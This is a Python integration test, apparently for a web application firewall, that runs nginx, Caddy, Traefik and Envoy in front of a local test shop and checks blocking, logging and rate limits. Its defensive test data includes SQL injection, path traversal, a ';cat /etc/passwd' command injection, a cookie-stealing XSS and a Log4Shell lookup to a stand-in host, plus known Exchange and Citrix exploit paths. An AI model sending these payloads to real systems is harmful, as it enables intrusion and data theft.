"""The web door and the web log readers with real nginx, Caddy, Traefik and Envoy.

Each server has three sites in front of the same small shop:
  closed  asks the door and refuses when nobody answers
  open    asks the door and lets pass when nobody answers (Traefik cannot do that)
  plain   does not ask; here only the log reader sees the request

Needs: docker with host networking, root, ONESEC_BIN, and graphql-core for the
GraphQL server (tests/real/graphql-requirements.txt).
"""
import http.client
import json
import os
import signal
import socket
import statistics
import subprocess
import tempfile
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import graphql

from lib import BIN, Engine, check, free_port, run_row, sh, wait

ROW = "WEB-DOOR"
IMAGES = {
    "nginx": "nginx:1.31.2-alpine@sha256:54f2a904c251d5a34adf545a72d32515a15e08418dae0266e23be2e18c66fefa",
    "caddy": "caddy:2.11.9-alpine@sha256:003a97808e781aa9f7e75cc2f43d34d461099031faf5e20faefb9f61126836f0",
    "traefik": "traefik:v3.8.3@sha256:1b619d8d1a5b81c0669c88bb131d09e8fbf578f5105e6d4bc516121ef7db0a09",
    "envoy": "envoyproxy/envoy:v1.39.6@sha256:1fde8efee875e4e4f6a39a90fe49d9338e1caacce5762034ef9fb4bbb9ad6aed",
}
WORK = tempfile.mkdtemp(prefix="door-")
LOGS = os.path.join(WORK, "logs")
DOOR, APP = free_port(), free_port()
PORTS = {name: {site: free_port() for site in ("closed", "open", "plain")} for name in IMAGES}
MODULES = {"injection_shield": {}, "api_fortress": {"graphql_max_cost": 50000}}
# Every server gets its own visitors, so that an alert tells where it comes from.
VISITOR = {name: {"door": f"127.0.{i}.2", "plain": f"127.0.{i}.3", "forger": f"127.0.{i}.4"} for i, name in enumerate(IMAGES, 1)}
EAGER = {name: f"127.0.{i}.5" for i, name in enumerate(IMAGES, 1)}
UNWANTED = {name: f"127.0.40.{i}" for i, name in enumerate(IMAGES, 1)}
FORGED = "198.51.100.77"

ATTACKS = {
    "SQL": ("/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", {}),
    "script": ("/search?q=%3Cscript%3Efetch(%27//x.example/%27%2Bdocument.cookie)%3C/script%3E", {}),
    "file": ("/download?file=../../../../etc/passwd", {}),
    "command": ("/ping?host=127.0.0.1%3Bcat%20/etc/passwd", {}),
    "lookup in a header": ("/", {"User-Agent": "${jndi:ldap://x.example/a}"}),
    "head line": ("/go?next=/a%0d%0aSet-Cookie:%20session=1", {}),
}
ORDINARY = [
    ("/", {}), ("/products?category=chairs&sort=price&page=2", {}), ("/search?q=Peter%27s+select+chairs+from+Norway", {}),
    ("/search?q=5+%3C+7+and+9+%3E+2", {}), ("/blog/how-to-drop-a-table-saw", {}), ("/login?next=%2Fcart", {}), ("/files/report%202026.pdf", {}),
    ("/search?q=%C3%A4pfel", {"Cookie": "session=5f2b8c1d9e; theme=dark"}), ("/go?url=https%3A%2F%2Fshop.example%2Fa.php", {}), ("/api/items/7", {"Authorization": "Bearer abc.def.ghi"}),
]
reached = []

schema = graphql.build_schema("""
type Query { users(first: Int = 10): [User!]! }
type User { id: ID! name: String posts(first: Int = 10): [Post!]! }
type Post { id: ID! title: String }
""")


class Root:
    def users(self, _info, first):
        return [{"id": i, "name": f"user {i}", "posts": lambda _info, first: [{"id": n, "title": "t"} for n in range(first)]} for i in range(first)]


class Shop(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def answer(self):
        body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
        reached.append(f"{self.command} {self.path} {body[:200]}")
        url = urllib.parse.urlsplit(self.path)
        text = b"ok\n"
        if url.path == "/graphql":
            query = json.loads(body)["query"] if body else urllib.parse.parse_qs(url.query)["query"][0]
            done = graphql.graphql_sync(schema, query, Root())
            text = json.dumps({"data": done.data, "errors": [e.message for e in done.errors or []]}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(text)))
        self.end_headers()
        self.wfile.write(text)

    do_GET = do_POST = do_DELETE = answer

    def log_message(self, *args):
        pass


def nginx_settings():
    def site(name, extra):
        return f"""server {{ listen {PORTS['nginx'][name]};
  auth_request /_onesec; auth_request_set $onesec_request $upstream_http_x_onesec_request; error_page 403 = @refused; error_page 401 = /_onesec_check;
  location / {{ proxy_set_header Host $host; proxy_pass http://127.0.0.1:{APP}; }}
  location ~ \\.php$ {{ proxy_set_header Host $host; proxy_pass http://127.0.0.1:{APP}; }}
  location @refused {{ default_type text/plain; return 403 "Request refused. Number: $onesec_request\\n"; }}
  location = /_onesec_check {{ internal; auth_request off; proxy_pass http://onesec/check/nginx; proxy_http_version 1.1; proxy_set_header Connection "";
    proxy_pass_request_body off; proxy_set_header Content-Length ""; proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for; proxy_set_header X-Onesec-Request $onesec_request; }}
  location = /_onesec {{ internal; proxy_pass http://onesec/ask/nginx; proxy_http_version 1.1; proxy_set_header Connection "";
    proxy_pass_request_body off; proxy_set_header Content-Length ""; proxy_set_header Host $host;
    proxy_set_header X-Original-URI $request_uri; proxy_set_header X-Original-Method $request_method;
    proxy_set_header X-Original-Content-Length $content_length; proxy_set_header X-Original-Transfer-Encoding $http_transfer_encoding;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for; proxy_connect_timeout 1s; proxy_read_timeout 1s; {extra} }}
  location @onesec_down {{ return 204; }} }}
"""
    return f"""worker_processes 1; error_log /logs/nginx-error.log; pid /tmp/nginx.pid;
events {{}}
http {{ access_log /logs/nginx.log combined;
upstream onesec {{ server 127.0.0.1:{DOOR}; keepalive 16; }}
{site('closed', '')}{site('open', 'error_page 502 504 = @onesec_down;')}
server {{ listen {PORTS['nginx']['plain']}; location / {{ proxy_pass http://127.0.0.1:{APP}; }} }}
}}
"""


def caddy_settings():
    log = "log {\n output file /logs/caddy.log {\n mode 0644\n }\n format json\n }"
    ask = f"forward_auth 127.0.0.1:{DOOR} {{\n uri /ask/caddy\n header_up X-Original-Content-Length {{header.Content-Length}}\n transport http {{\n dial_timeout 1s\n response_header_timeout 1s\n }}\n }}"
    app = f"reverse_proxy 127.0.0.1:{APP}"
    ports = PORTS["caddy"]
    return f"""{{
 admin off
 auto_https off
 persist_config off
}}
:{ports['closed']} {{
 {log}
 route {{
 {ask}
 {app}
 }}
}}
:{ports['open']} {{
 {log}
 route {{
 {ask}
 {app}
 }}
 handle_errors 502 503 504 {{
 {app}
 }}
}}
:{ports['plain']} {{
 {log}
 {app}
}}
"""


def traefik_settings():
    app = {"loadBalancer": {"servers": [{"url": f"http://127.0.0.1:{APP}"}]}}
    return json.dumps({"http": {  # JSON is also YAML
        "routers": {"closed": {"entryPoints": ["closed"], "rule": "PathPrefix(`/`)", "middlewares": ["onesec"], "service": "app"},
                    "plain": {"entryPoints": ["plain"], "rule": "PathPrefix(`/`)", "service": "app"}},
        "middlewares": {"onesec": {"forwardAuth": {"address": f"http://127.0.0.1:{DOOR}/ask/traefik", "forwardBody": True, "maxBodySize": 65536}}},
        "services": {"app": app}}})


def envoy_settings():
    def cluster(name, port):
        return {"name": name, "type": "STATIC", "connect_timeout": "1s", "load_assignment": {"cluster_name": name, "endpoints": [
            {"lb_endpoints": [{"endpoint": {"address": {"socket_address": {"address": "127.0.0.1", "port_value": port}}}}]}]}}

    def listener(site):
        kind = "type.googleapis.com/envoy.extensions."
        filters = [{"name": "router", "typed_config": {"@type": kind + "filters.http.router.v3.Router"}}]
        if site != "plain":
            filters.insert(0, {"name": "onesec", "typed_config": {
                "@type": kind + "filters.http.ext_authz.v3.ExtAuthz", "failure_mode_allow": site == "open",
                "allowed_headers": {"patterns": [{"safe_regex": {"regex": ".*"}}]},
                "with_request_body": {"max_request_bytes": 65536, "allow_partial_message": True},
                "http_service": {"server_uri": {"uri": f"http://127.0.0.1:{DOOR}", "cluster": "onesec", "timeout": "1s"}, "path_prefix": "/ask/envoy"}}})
        fields = {"start_time": "%START_TIME%", "method": "%REQ(:METHOD)%", "path": "%REQ(X-ENVOY-ORIGINAL-PATH?:PATH)%", "response_code": "%RESPONSE_CODE%",
                  "response_flags": "%RESPONSE_FLAGS%", "bytes_sent": "%BYTES_SENT%", "authority": "%REQ(:AUTHORITY)%", "user_agent": "%REQ(USER-AGENT)%",
                  "downstream_remote_address": "%DOWNSTREAM_REMOTE_ADDRESS%", "upstream_host": "%UPSTREAM_HOST%"}
        return {"name": site, "address": {"socket_address": {"address": "127.0.0.1", "port_value": PORTS["envoy"][site]}}, "filter_chains": [{"filters": [
            {"name": "http", "typed_config": {"@type": kind + "filters.network.http_connection_manager.v3.HttpConnectionManager", "stat_prefix": site,
             "use_remote_address": True, "http_filters": filters,
             "access_log": [{"name": "file", "typed_config": {"@type": kind + "access_loggers.file.v3.FileAccessLog", "path": "/logs/envoy.log", "log_format": {"json_format": fields}}}],
             "route_config": {"virtual_hosts": [{"name": "shop", "domains": ["*"], "routes": [{"match": {"prefix": "/"}, "route": {"cluster": "shop"}}]}]}}}]}]}

    return json.dumps({"static_resources": {"listeners": [listener(s) for s in ("closed", "open", "plain")], "clusters": [cluster("onesec", DOOR), cluster("shop", APP)]}})


def start_servers():
    os.makedirs(LOGS)
    os.chmod(WORK, 0o755)
    os.chmod(LOGS, 0o777)
    for name in IMAGES:
        open(os.path.join(LOGS, name + ".log"), "w").close()
        os.chmod(os.path.join(LOGS, name + ".log"), 0o666)
    parts = {
        "nginx": (nginx_settings(), "/etc/nginx/nginx.conf", [], []),
        "caddy": (caddy_settings(), "/etc/caddy/Caddyfile", [], []),
        "traefik": (traefik_settings(), "/etc/traefik/dynamic.yml", [], [
            f"--entrypoints.closed.address=127.0.0.1:{PORTS['traefik']['closed']}", f"--entrypoints.plain.address=127.0.0.1:{PORTS['traefik']['plain']}",
            "--providers.file.filename=/etc/traefik/dynamic.yml", "--accesslog=true", "--accesslog.filepath=/logs/traefik.log", "--accesslog.format=json",
            "--global.checknewversion=false", "--global.sendanonymoususage=false"]),
        "envoy": (envoy_settings(), "/etc/envoy/envoy.yaml", ["-e", "ENVOY_UID=0"], ["-c", "/etc/envoy/envoy.yaml", "--log-level", "warning"]),
    }
    for name, (text, inside, options, command) in parts.items():
        path = os.path.join(WORK, name + ".conf")
        with open(path, "w") as f:
            f.write(text)
        os.chmod(path, 0o644)
        sh("docker", "run", "-d", "--name", "door-" + name, "--network", "host", "-v", f"{path}:{inside}:ro", "-v", f"{LOGS}:/logs", *options, IMAGES[name], *command)
    for name in IMAGES:
        if not wait(lambda: up(PORTS[name]["plain"]), 60):
            raise RuntimeError(f"{name} did not start: {subprocess.run(['docker', 'logs', 'door-' + name], capture_output=True, text=True).stderr[-1500:]}")


def up(port):
    try:
        return ask(port, "/")[0] == 200
    except OSError:
        return False


def ask(port, target, headers=None, visitor="127.0.0.1", body=None, method=None):
    """Send the address line exactly as it stands here."""
    connection = http.client.HTTPConnection("127.0.0.1", port, timeout=30, source_address=(visitor, 0))
    try:
        connection.request(method or ("POST" if body else "GET"), target, body=body, headers={"Host": "shop.example", "User-Agent": "Mozilla/5.0", **(headers or {})})
        answer = connection.getresponse()
        return answer.status, answer.read().decode(errors="replace")
    finally:
        connection.close()


def sites(name):
    return [s for s in ("closed", "open") if not (name == "traefik" and s == "open")]


def found(engine, visitor):
    return [a for a in engine.alerts() if (a.get("metadata") or {}).get("source_ip") == visitor]


def ordinary_everywhere(what):
    for name in IMAGES:
        bad = [f"{site} {target}: {status}" for site in sites(name) for target, headers in ORDINARY
               for status in [ask(PORTS[name][site], target, headers, VISITOR[name]["door"])[0]] if status != 200]
        check(f"{name}, {what}", not bad, f"{len(ORDINARY) * len(sites(name))} ordinary requests, refused: {bad}")


def watching(engine):
    """The door is on, and nothing is switched to refuse."""
    ordinary_everywhere("door only reports")
    time.sleep(3)
    check("ordinary requests raise no alert", not engine.alerts("injection_shield"), f"{[a['description'] for a in engine.alerts('injection_shield')][:3]}")
    for name in IMAGES:
        codes = [ask(PORTS[name]["closed"], target, headers, VISITOR[name]["door"])[0] for target, headers in ATTACKS.values()]
        check(f"{name}, attacks pass while the door only reports", codes == [200] * len(ATTACKS), f"{codes}")
        reports = wait(lambda: (lambda rows: rows if len(rows) >= len(ATTACKS) else None)(found(engine, VISITOR[name]["door"])), 20) or found(engine, VISITOR[name]["door"])
        check(f"{name}, attacks are reported", len(reports) >= len(ATTACKS), f"{len(reports)} alerts for {len(ATTACKS)} attacks")
        plain = [ask(PORTS[name]["plain"], target, headers, VISITOR[name]["plain"])[0] for target, headers in ATTACKS.values()]
        in_log = [k for k in ATTACKS if k != "lookup in a header" or name in ("nginx", "caddy", "envoy")]  # Traefik writes no head lines by itself
        rows = wait(lambda: (lambda rows: rows if len(rows) >= len(in_log) else None)(found(engine, VISITOR[name]["plain"])), 30) or found(engine, VISITOR[name]["plain"])
        check(f"{name}, log reader", plain == [200] * len(ATTACKS) and len(rows) >= len(in_log),
              f"{len(rows)} alerts with the visitor's address for {len(in_log)} attacks in the real log")
    time.sleep(5)
    for name in IMAGES:
        rows = [a for a in found(engine, VISITOR[name]["door"]) if a["module"] == "injection_shield"]
        twice = [a["description"] for a in rows if "web door" not in a["description"]]
        check(f"{name}, the log line of a reported request raises no second alert", not twice, f"{len(rows)} alerts, second ones: {twice[:2]}")
    state = engine.get("/api/v1/status")["web_door"]
    check("status of the door", state["mode"] == "watch" and state["refused"] == 0 and state["reported"] >= len(ATTACKS) * len(IMAGES), json.dumps(state))


def blocking(engine):
    ordinary_everywhere("door refuses attacks")
    for name in IMAGES:
        for site in sites(name):
            reached.clear()
            answers = [ask(PORTS[name][site], target, headers, VISITOR[name]["door"]) for target, headers in ATTACKS.values()]
            check(f"{name}, {site}: attacks refused", [s for s, _ in answers] == [403] * len(ATTACKS) and not reached,
                  f"{dict(zip(ATTACKS, [s for s, _ in answers]))}, reached the shop: {reached}")
        check(f"{name}, the visitor gets a number", all(any(len(w) == 16 for w in text.replace(".", " ").split()) for _, text in answers), repr(answers[0][1][:160]))
        ask(PORTS[name]["closed"], ATTACKS["SQL"][0], {"X-Forwarded-For": FORGED, "X-Original-URI": "/", "X-Forwarded-Uri": "/", "X-Original-Method": "GET"}, VISITOR[name]["forger"])
        rows = wait(lambda: found(engine, VISITOR[name]["forger"]), 15)
        check(f"{name}, a visitor cannot name somebody else or another page", bool(rows) and not found(engine, FORGED), f"alerts for the real address: {len(rows or [])}, for the invented one: {len(found(engine, FORGED))}")
        form = b"id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--"
        status, _ = ask(PORTS[name]["closed"], "/form", {"Content-Type": "application/x-www-form-urlencoded"}, VISITOR[name]["door"], body=form)
        sees = name in ("traefik", "envoy")
        check(f"{name}, attack in the body {'refused' if sees else 'not seen, as documented'}", status == (403 if sees else 200), f"status {status}")
    reached.clear()
    status, _ = ask(PORTS["nginx"]["closed"], "/index.php?" + ATTACKS["SQL"][0].partition("?")[2], None, VISITOR["nginx"]["door"])
    check("nginx: a second location asks the door too", status == 403 and not reached, f"status {status}")
    status, _ = ask(PORTS["envoy"]["closed"], "/sale-50%-off", None, VISITOR["envoy"]["door"])
    check("envoy: a lone percent sign is no attack", status == 200, f"status {status}")
    # A head line that the door cannot read must not open an open site.
    reached.clear()
    with socket.create_connection(("127.0.0.1", PORTS["nginx"]["open"]), 10) as raw:
        raw.sendall(f"GET {ATTACKS['SQL'][0]} HTTP/1.1\r\nHost: shop.example\r\nX-A: \x01\r\nConnection: close\r\n\r\n".encode())
        line = raw.recv(200).split(b"\r\n")[0].decode(errors="replace")
    check("nginx, open: a broken head line does not open the door", " 200" not in line and not reached, line)
    graphql_limits(engine)


def graphql_limits(engine):
    fine = "query($n: Int = 20) { users(first: $n) { id name posts(first: 5) { id title } } }"
    costly = "{ users(first: 300) { posts(first: 300) { id title } } }"
    loop = "{ users { ...a } } fragment a on User { name ...b } fragment b on User { id ...a }"
    times = {}
    for what, query in (("ordinary", fine), ("costly", costly)):
        start = time.monotonic()
        status, text = ask(APP, "/graphql", {"Content-Type": "application/json"}, body=json.dumps({"query": query}).encode())
        times[what] = time.monotonic() - start
        check(f"GraphQL server answers the {what} query", status == 200 and json.loads(text)["errors"] == [], f"{times[what] * 1000:.0f} ms")
    check("the costly query really costs more", times["costly"] > 5 * times["ordinary"], f"{times}")
    for name, by in (("nginx", "address"), ("envoy", "body"), ("traefik", "body")):
        def send(query):
            if by == "address":
                return ask(PORTS[name]["closed"], "/graphql?query=" + urllib.parse.quote(query), None, VISITOR[name]["door"])[0]
            return ask(PORTS[name]["closed"], "/graphql", {"Content-Type": "application/json"}, VISITOR[name]["door"], body=json.dumps({"query": query}).encode())[0]
        got = {"ordinary": send(fine), "schema": send(graphql.get_introspection_query()), "costly": send(costly), "loop": send(loop)}
        check(f"{name}, GraphQL limits in the {by}", got == {"ordinary": 200, "schema": 200, "costly": 403, "loop": 403}, f"{got}")


def own_rules(engine):
    """Addresses, limits and rules of the owner. The servers hand on who the visitor is."""
    for name in IMAGES:
        port, other = PORTS[name]["closed"], VISITOR[name]["door"]
        reached.clear()
        got = [ask(port, "/", None, UNWANTED[name])[0], ask(port, "/", {"X-Forwarded-For": other}, UNWANTED[name])[0]]
        check(f"{name}, a visitor from a refused range", got == [403, 403] and not reached, f"{got}")
        got = [ask(port, "/login", None, EAGER[name])[0] for _ in range(10)]
        check(f"{name}, the limit of /login", got == [200] * 5 + [403] * 5, f"{got}")
        got = [ask(port, "/", None, EAGER[name])[0], ask(port, "/login", None, other)[0]]
        check(f"{name}, the limit counts only this page and this visitor", got == [200, 200], f"{got}")
        got = [ask(port, "/internal/a", None, other)[0], ask(port, "/internals", None, other)[0], ask(port, "/", None, other, method="DELETE")[0]]
        check(f"{name}, own rules", got == [403, 200, 403], f"{got}")
        rows = wait(lambda: found(engine, EAGER[name]), 15) or []
        check(f"{name}, one alert for the visitor over the limit", [a["type"] for a in rows] == ["web_request_limit"], f"{[a['title'] for a in rows]}")
    state, servers = engine.get("/api/v1/status")["web_door"], len(IMAGES)
    check("the status counts each kind of refusal", [state[k] for k in ("refused_address", "refused_limit", "refused_rule", "refused")] == [2 * servers, 5 * servers, 2 * servers, 9 * servers], json.dumps(state))


def persons_places_sizes(engine):
    """Limits for each signed-in person, countries and the size of a request."""
    for i, name in enumerate(IMAGES, 1):
        port, home, abroad = PORTS[name]["closed"], f"127.0.{i}.6", f"127.0.{i + 50}.6"
        got = {who: [ask(port, "/account", {"Cookie": f"theme=dark; sid={who}-{name}"}, home)[0] for _ in range(6)] for who in ("ann", "bob")}
        check(f"{name}, two people at one address have a limit each", list(got.values()) == [[200] * 4 + [403] * 2] * 2, f"{got}")
        got = [ask(port, "/account", {"Cookie": f"sid=eve-{name}"}, f"127.0.{i}.{20 + n}")[0] for n in range(6)]
        check(f"{name}, one person at six addresses has one limit", got == [200] * 4 + [403] * 2, f"{got}")
        got = [ask(port, "/account", {"Cookie": f"sid=new{n}"}, f"127.0.{i}.7")[0] for n in range(25)]
        check(f"{name}, invented names do not help: the limit of the address stays", got == [200] * 20 + [403] * 5, f"{got.count(200)} of {len(got)} passed")
        got = [ask(port, "/admin/a", None, home)[0], ask(port, "/admin/a", None, abroad)[0], ask(port, "/", None, abroad)[0], ask(port, "/admin/a", None, VISITOR[name]["plain"])[0]]
        check(f"{name}, /admin/ only from one country, an unknown address passes", got == [200, 403, 200, 200], f"{got}")
        reached.clear()
        kind = {"Content-Type": "application/x-www-form-urlencoded"}
        got = [ask(port, page, kind, home, body=b"text=" + b"a" * size)[0] for page, size in (("/contact", 2_000), ("/contact", 20_000), ("/other", 20_000))]
        check(f"{name}, a form of 20 KB is too large for one page only", got == [200, 403, 200] and len(reached) == 2, f"{got}")
        if name in ("nginx", "caddy"):
            got = [ask(port, "/strict", kind, home, body=b"text=a")[0], ask(port, "/strict", None, home)[0], ask(port, "/strict", kind, home, body=iter([b"text=a"]))[0]]
            check(f"{name}, a request that hides its length is refused where the owner says so", got == [200, 200, 403], f"{got}")
        people = [a for a in wait(lambda: (lambda rows: rows if len(rows) >= 3 else None)([a for a in engine.alerts() if "counted by the cookie sid" in a["description"] and f"at 127.0.{i}." in a["description"]]), 15) or []]
        check(f"{name}, one alert for each person over the limit", len(people) == 3, f"{[a['description'][:90] for a in people]}")
    events = json.dumps(engine.get("/api/v1/events?limit=500"))
    with open(engine.log, errors="replace") as f:
        leaked = [who for who in ("ann-", "bob-", "eve-") if who in events or who in f.read() or who in json.dumps(engine.alerts())]
    check("no cookie value is kept", not leaked and "web_request_limit" in events, f"{leaked}")


EXPLOITS = {
    "Exchange": "/autodiscover/autodiscover.json?@shop.example/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@shop.example",
    "Citrix": "/vpn/../vpns/cfg/smb.conf",
}
MAIL_PROGRAMS = ("/autodiscover/autodiscover.json?Email=ann%40shop.example&Protocol=EWS&RedirectCount=1", "/autodiscover/autodiscover.json/v1.0/ann@shop.example?Protocol=ActiveSync",
                 "/mapi/nspi/?MailboxId=7d1a@shop.example", "/vpn/index.html", "/vpns/portal/homepage.html")


def known_holes(engine):
    for i, name in enumerate(IMAGES, 1):
        port, good = PORTS[name]["closed"], f"127.0.{i}.8"
        got = [ask(port, target, None, good)[0] for target in MAIL_PROGRAMS]
        check(f"{name}, mail programs and gateway pages pass", got == [200] * len(MAIL_PROGRAMS), f"{got}")
        # Traefik cleans the address first, so the way out of the folder is gone before anybody asks.
        for n, (what, target) in enumerate(EXPLOITS.items()):
            if (name, what) == ("traefik", "Citrix"):
                continue
            visitor = f"127.0.{i}.{9 + n}"
            status = ask(port, target, None, visitor)[0]
            rows = wait(lambda: found(engine, visitor), 15) or []
            check(f"{name}, the old hole of {what} is refused and named once", status == 403 and len(rows) == 1 and "CVE-20" in rows[0]["description"], f"{status} {[(a['type'], a['description'][-200:]) for a in rows]}")
        check(f"{name}, no alert about them", not found(engine, good), f"{[a['title'] for a in found(engine, good)]}")


EDITOR = "%3Cscript%3Edocument.cookie%3C/script%3E"


def exceptions(engine):
    """One field of one page may hold a script. The same text anywhere else is refused."""
    for i, name in enumerate(IMAGES, 1):
        port, visitor = PORTS[name]["closed"], f"127.0.{i}.11"
        pages = {"the page and field of the exception": f"/posts/new?text={EDITOR}", "another field": f"/posts/new?title={EDITOR}", "another page": f"/posts/old?text={EDITOR}",
                 "another attack in the same field": "/posts/new?text=1%27%20UNION%20SELECT%20username,password%20FROM%20users--"}
        got = {what: ask(port, target, None, visitor)[0] for what, target in pages.items()}
        check(f"{name}, an exception opens one field for one kind", list(got.values()) == [200, 403, 403, 403], f"{got}")
        rows = wait(lambda: (lambda rows: rows if len(rows) >= 3 else None)(found(engine, visitor)), 15) or found(engine, visitor)
        check(f"{name}, and keeps only that one quiet", len(rows) == 3, f"{[a['description'][:80] for a in rows]}")
    listed = sh(BIN, "api", "exceptions", "--config", engine.path, "--api-key", engine.key, env=engine.env(), cwd=engine.folder).stdout
    row = next((line.split("\u2502") for line in listed.splitlines() if "/posts/new" in line), [])
    kept = [int(cell) for cell in row if cell.strip().isdigit()]
    check("1sec api exceptions counts what they kept quiet", len(kept) == 1 and kept[0] >= len(IMAGES) and kept[0] % len(IMAGES) == 0, listed[-500:])


BROWSER = '''
const script = require("fs").readFileSync(0, "utf8").match(/<script[^>]*>([^]*)<\\/script>/)[1];
const kept = {};
globalThis.document = {cookie: "", getElementById: () => ({set textContent(text) { console.error(text); }})};
globalThis.sessionStorage = {getItem: k => kept[k] ?? null, setItem: (k, v) => { kept[k] = v; }};
globalThis.location = {protocol: "http:", reload: () => { console.log(document.cookie.split(";")[0]); }};
(0, eval)(script);
'''


def human_check(engine):
    """The page of the human check, and its own script, run by node."""
    for name in IMAGES:
        port, visitor, other = PORTS[name]["closed"], VISITOR[name]["door"], VISITOR[name]["plain"]
        reached.clear()
        status, page = ask(port, "/members/a", None, visitor)
        check(f"{name}, the check page comes first", status == 403 and "One moment" in page and not reached, f"{status} {page[:120]!r}")
        start = time.monotonic()
        run = subprocess.run(["node", "-e", BROWSER], input=page, capture_output=True, text=True, timeout=60)
        cookie = run.stdout.strip()
        check(f"{name}, the script of the page finds the answer", cookie.startswith("onesec_check="), f"{time.monotonic() - start:.1f} s {run.stderr[-200:]}")
        got = [ask(port, "/members/a", {"Cookie": cookie}, visitor)[0], ask(port, "/members/a", {"Cookie": cookie}, other)[0], ask(port, "/", None, visitor)[0]]
        check(f"{name}, the answer counts for this visitor only", got == [200, 403, 200], f"{got}")
        got = [ask(port, "/search", None, visitor)[0] for _ in range(5)]
        check(f"{name}, a busy visitor is asked", got == [200] * 3 + [403] * 2, f"{got}")
    state = engine.get("/api/v1/status")["web_door"]
    check("the status counts the checks", state["sent_to_check"] == 4 * len(IMAGES) and state["refused"] == 0, json.dumps(state))


def not_answering(what, names):
    for name in names:
        for site in sites(name):
            reached.clear()
            status, _ = ask(PORTS[name][site], "/", None, VISITOR[name]["door"])
            if site == "open":
                check(f"{name}, open, {what}: lets pass", status == 200 and bool(reached), f"status {status}")
            else:
                check(f"{name}, closed, {what}: refuses", status != 200 and not reached, f"status {status}")


def speed(what):
    for name in IMAGES:
        row = []
        for site in ("plain", "closed"):
            connection = http.client.HTTPConnection("127.0.0.1", PORTS[name][site], timeout=30)
            took = []
            for i in range(400):
                start = time.perf_counter()
                connection.request("GET", f"/products?category=chairs&page={i}", headers={"Host": "shop.example", "User-Agent": "Mozilla/5.0 (X11; Linux x86_64)", "Cookie": "session=5f2b8c1d9e; theme=dark"})
                connection.getresponse().read()
                took.append((time.perf_counter() - start) * 1000)
            connection.close()
            took.sort()
            row.append((statistics.median(took), took[int(len(took) * 0.99)]))
        print(f"INFO {name}, {what}: without the door {row[0][0]:.2f} ms (99 of 100 under {row[0][1]:.2f}), with the door {row[1][0]:.2f} ms (99 of 100 under {row[1][1]:.2f})", flush=True)


def body():
    shop = ThreadingHTTPServer(("127.0.0.1", APP), Shop)
    threading.Thread(target=shop.serve_forever, daemon=True).start()
    start_servers()
    door = {"enabled": True, "listen": f"127.0.0.1:{DOOR}", "trusted_proxies": ["127.0.0.1"], "time_limit_ms": 500}
    sources = [{"type": "nginx" if name == "nginx" else "json", "log_path": os.path.join(LOGS, name + ".log"), "tag": name} for name in IMAGES]
    with Engine(MODULES, {"web_door": door, "collectors": {"enabled": True, "sources": sources}}, name="watch") as engine:
        time.sleep(3)
        watching(engine)
    block = [{"path": "/*", "rules": ["all"]}, {"path": "/graphql", "rules": ["graphql_cost"]}]
    with Engine(MODULES, {"web_door": {**door, "block": block}}, name="dry") as engine:
        answers = [ask(PORTS[name]["closed"], *ATTACKS["SQL"], VISITOR[name]["door"])[0] for name in IMAGES]
        state = engine.get("/api/v1/status")["web_door"]
        check("dry_run: nothing is refused, and the status counts it", answers == [200] * len(IMAGES) and state["refused"] == 0 and state["held_back"] == len(IMAGES), f"{answers} {json.dumps(state)}")
    rules = {"refuse_addresses": ["127.0.40.0/24"], "limits": [{"path": "/login", "requests": 5, "per": "1m"}], "deny": [{"path": "/internal/*"}, {"path": "/*", "methods": ["DELETE"]}]}
    with Engine(MODULES, {"web_door": {**door, **rules}, "enforcement": {"enabled": False, "dry_run": False}}, name="rules") as engine:
        own_rules(engine)
    countries = os.path.join(WORK, "countries.csv")
    with open(countries, "w") as f:
        f.writelines(f"127.0.{i}.5,127.0.{i}.255,CH\n127.0.{i + 50}.0,127.0.{i + 50}.255,FR\n" for i in range(1, len(IMAGES) + 1))
    rules = {"ip_country_file": countries, "limits": [{"path": "/account", "requests": 20, "per": "1m"}, {"path": "/account", "requests": 4, "per": "1m", "by": "cookie:sid"}],
             "deny": [{"path": "/admin/*", "not_countries": ["CH"]}, {"path": "/contact", "larger_than_kb": 8}, {"path": "/strict", "larger_than_kb": 8, "or_no_length": True}]}
    with Engine(MODULES, {"web_door": {**door, **rules}, "enforcement": {"enabled": False, "dry_run": False}}, name="persons") as engine:
        persons_places_sizes(engine)
    with Engine(MODULES, {"web_door": {**door, "block": [{"path": "/*", "rules": ["known_exploit"]}]}, "enforcement": {"enabled": False, "dry_run": False}}, name="holes") as engine:
        known_holes(engine)
    open_field = {"exceptions": [{"path": "/posts/new", "parameter": "text", "rules": ["xss"], "until": time.strftime("%Y-%m-%d", time.gmtime(time.time() + 30 * 86400)), "reason": "editors write HTML here"}]}
    with Engine({**MODULES, "injection_shield": open_field}, {"web_door": {**door, "block": [{"path": "/*", "rules": ["all"]}]}, "enforcement": {"enabled": False, "dry_run": False}}, name="exceptions") as engine:
        exceptions(engine)
    checks = [{"path": "/members/*"}, {"path": "/search", "after": 3, "per": "1m"}]
    with Engine(MODULES, {"web_door": {**door, "human_check": checks}, "enforcement": {"enabled": False, "dry_run": False}}, name="human") as engine:
        human_check(engine)
    # Only the door acts here: the engine itself changes nothing on this machine.
    with Engine(MODULES, {"web_door": {**door, "block": block}, "enforcement": {"enabled": False, "dry_run": False}}, name="block") as engine:
        blocking(engine)
        speed("four servers on one small machine")
        state = engine.get("/api/v1/status")["web_door"]
        check("the door was never unsure about an ordinary request", state["unsure"] == 0, json.dumps(state))
        os.kill(engine.proc.pid, signal.SIGSTOP)
        try:
            not_answering("1-SEC hangs", ("nginx", "caddy", "envoy"))
        finally:
            os.kill(engine.proc.pid, signal.SIGCONT)
    not_answering("1-SEC is stopped", IMAGES)


def main():
    try:
        body()
    finally:
        for name in IMAGES:
            logs = subprocess.run(["docker", "logs", "--tail", "15", "door-" + name], capture_output=True, text=True)
            print(f"--- {name}\n{(logs.stdout + logs.stderr)[-1500:]}", flush=True)
            subprocess.run(["docker", "rm", "-f", "door-" + name], capture_output=True)


if __name__ == "__main__":
    run_row(ROW, main)
